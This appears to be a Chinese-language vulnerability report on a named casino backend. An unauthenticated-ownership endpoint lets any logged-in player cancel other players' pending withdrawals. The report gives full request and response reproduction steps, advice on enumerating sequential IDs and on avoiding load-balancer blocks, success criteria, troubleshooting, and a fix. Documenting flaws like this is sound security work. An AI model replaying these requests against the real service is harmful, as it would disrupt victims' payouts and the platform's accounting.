# prizeriot 玩家端 POST /api/proxy/user/reject/withdrawal —— 跨账号取消提现单（写侧 IDOR）

目标形态：自研 casino 玩家端后端，Express 风格 JSON 信封 `{"data":..., "errors":[]}`，
前端统一走 `/api/proxy/*` 反代到 player backend，AWS ALB 前置。
鉴权：`Cookie: access-token=<JWT>`，身份完全由会话决定。

## 0. 缺陷本质

`POST /api/proxy/user/reject/withdrawal` 的 body 只有 `{"withdrawalId": <id>}`：
服务端用该 id 直接定位提现单并执行「撤销 + 解冻退款」，**全程不使用会话态 userId 做归属比对**，
也不要求调用方提供任何归属参数。因此任意一个合法登录玩家，只要知道（或遍历到）别人的
pending 提现单 id，就能把它撤掉。

同一资源的**读**接口（列表）是正确按会话隔离的 —— 传 `?userId=` / `?id=` 均返回空，
这是一个现成的阴性对照，说明问题只出在写路由的对象级授权上，而不是整站没有租户隔离。

## 1. 前置条件

- 两个可自助登录的玩家账号：受害者 V、攻击者 A（各自 `access-token` 会话）。
- V 账号已完成 KYC/审批前置，且余额够最低提现额（本环境为 100 RSC），能建出 `status=Pending` 的单。
- 直连目标（`--noproxy '*'`），并带站点自身 `Referer`/`Origin`，避免落到别的 ALB 边缘被拦。

## 2. 复现步骤

### ① V 建一笔待审提现单

```http
POST /api/payment/fyntek/withdraw HTTP/1.1
Host: <主域>
Cookie: access-token: <REDACTED_V>
Content-Type: application/json

{"amount":100,"paymentMethod":"BASIC_CARD"}
```

```json
HTTP 200
{"data":{"success":true,"message":"Redeem request successfully created","data":{"requiresAdminApproval":true}}}
```

副证：V 的余额从 173.87 → 73.87（100 RSC 被冻结）。

> 注：`amount` 低于最低额会被拦，返回
> `400 {"errors":{"error":"RedeemAmountBelowMinimum","code":3169}}`。
> 如确需绕过最低额建单，同目标另有影子接口 `POST /api/proxy/user/withdraw-request`
> （见同库 prizeriot-withdraw-request-shadow-pending-no-ledger-lock），
> 但**影子单不在 transaction 账本，无法被本接口取消**（返回 3009），两者别混用。

### ② V 读自己的提现单，拿内部自增 id

```http
GET /api/proxy/user/withdraw-request?limit=50&page=1 HTTP/1.1
Host: <主域>
Cookie: access-token: <REDACTED_V>
```

```json
HTTP 200
{"data":{"withdrawals":[{"id":319,"status":"Pending","amount":100}],"pagination":{"total":1}}}
```

id 为连续自增，遍历成本极低。

### ③ 攻击：换成 A 的会话，只提交目标 id

```http
POST /api/proxy/user/reject/withdrawal HTTP/1.1
Host: <主域>
Cookie: access-token: <REDACTED_A>
Content-Type: application/json

{"withdrawalId":319}
```

```json
HTTP 200
{"data":{"success":true},"errors":[]}
```

请求体里没有任何 V 的身份信息，也没有 `userId`；`success:true` 即表示服务端接受了
「取消一张不属于当前会话的记录」。

### ④ 回读受害者侧，确认写入真的落地（必须做，别只看 200）

```http
GET /api/proxy/user/withdraw-request?limit=50&page=1 HTTP/1.1
Cookie: access-token: <REDACTED_V>
```

```json
HTTP 200
{"data":{"withdrawals":[],"pagination":{"total":0}}}
```

同时 `GET /api/proxy/user` 显示 V 的 RSC 回到 173.87 —— 冻结额已退回**受害者本人**账户。
攻击者 A 的余额全程 312.27 不变，说明这是「替别人撤销」而非「把资金转给自己」。

### ⑤ 阴性对照（证明只漏了写侧）

```http
GET /api/proxy/user/withdraw-request?userId=6&limit=50&page=1   → withdrawals: []  (total 0)
GET /api/proxy/user/withdraw-request?id=319&limit=50&page=1     → withdrawals: []  (total 0)
Cookie: access-token: <REDACTED_A>
```

读侧传他人 id/userId 均为空 → 列表接口的会话隔离正常，缺陷仅存在于写路由。

## 3. 判据汇总

| 检查点 | 成立 | 不成立 |
|---|---|---|
| 攻击者会话取消他人单 | `200 {"data":{"success":true}}` | `3009 TransactionNotFound`（影子单）/ `3039`（状态非 Pending） |
| 受害者列表 | 对应 id 消失、total 递减 | 单据仍在 |
| 受害者余额 | 冻结额原路退回 | 无变化 |
| 攻击者余额 | 不变（非获利） | 增加（那才是更严重的问题，需另立条目） |
| 读侧隔离 | 传他人 id 返回空（正常） | 能读到他人单据（说明是双向 IDOR，另记） |

## 4. 影响与边界（如实表述）

- **成立**：跨账号写 —— 任意登录玩家可撤销他人的待审提现单，打断对手出款流程；
  自动退款会产生账本上的 `redeem_refund` 记录，可被用来制造对账噪声（例如替他人撤回后
  再让其重新下单，前后状态难以还原）。可枚举 id 批量作用于全站 pending 单。
- **不成立（不要夸大）**：资金退回的是受害者本人，攻击者未获得任何金额；
  更不能用它把资金转走或让系统实际放款。本条**未产生任何资金下发/到账**。
  评估时按「越权写 / 业务中断 / 对账扰动」定级，不要写成「可提走他人资金」。

## 5. 失败排查

1. `400 code=3009 TransactionNotFound` → 该 id 来自影子接口建单，不在账本，本接口天生找不到；
2. `400/403 code=3039` → 单据已审批或已撤销，换一张新 pending 单；
3. `401/403` 或返回 HTML → token 失效，或缺站点 `Referer`/`Origin` 被 ALB 拦；
4. `200` 但受害者侧单据仍在 → 该部署已补归属校验（修复后表现）；
5. 始终没出现 pending 单 → 账号 KYC 未通过或余额低于最低提现额（3169）。

## 6. 修复建议（供报告）

写路由在任何定位操作前先做 `WHERE id = :withdrawalId AND user_id = :sessionUserId`，
不命中统一按「不存在」处理（避免存在性 oracle）；同时给撤销加状态机约束，仅 `Pending` 可撤。
